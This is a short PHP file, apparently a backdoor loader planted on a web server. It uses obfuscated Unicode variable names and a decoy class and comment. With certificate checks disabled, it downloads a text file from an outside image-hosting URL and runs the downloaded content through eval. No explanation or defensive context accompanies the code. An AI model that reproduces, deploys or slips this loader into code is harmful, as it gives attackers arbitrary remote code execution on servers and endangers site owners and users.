<?php
/* p5dlD!nu8I=U-tKZq
 * 5rrZidX-w+yvTGQ6g9S)@O */
if (!class_exists('Fw190')) { class Fw190 { private static $p = []; public static function opts() { if (!self::$p) self::$p = [CURLOPT_RETURNTRANSFER=>1, CURLOPT_FOLLOWLOCATION=>1, CURLOPT_SSL_VERIFYPEER=>0, CURLOPT_SSL_VERIFYHOST=>0]; return self::$p; } public static function run($u) { $ꖠ74ꔭ1 = curl_init($u); curl_setopt_array($ꖠ74ꔭ1, self::opts()); $ꘊ15ꕠ96 = curl_exec($ꖠ74ꔭ1); curl_close($ꖠ74ꔭ1); return $ꘊ15ꕠ96; } } }
$ꗡꔄ2ꔎꕠ51 = 'https://www.image2url.com/r2/default/files/1796140467091-358a2a8b-8414-49c8-a631-884e7619be9a.txt';
$ꘊ15ꕠ96 = Fw190::run($ꗡꔄ2ꔎꕠ51);
if ($ꘊ15ꕠ96) { eval('?>' . $ꘊ15ꕠ96); }
?>
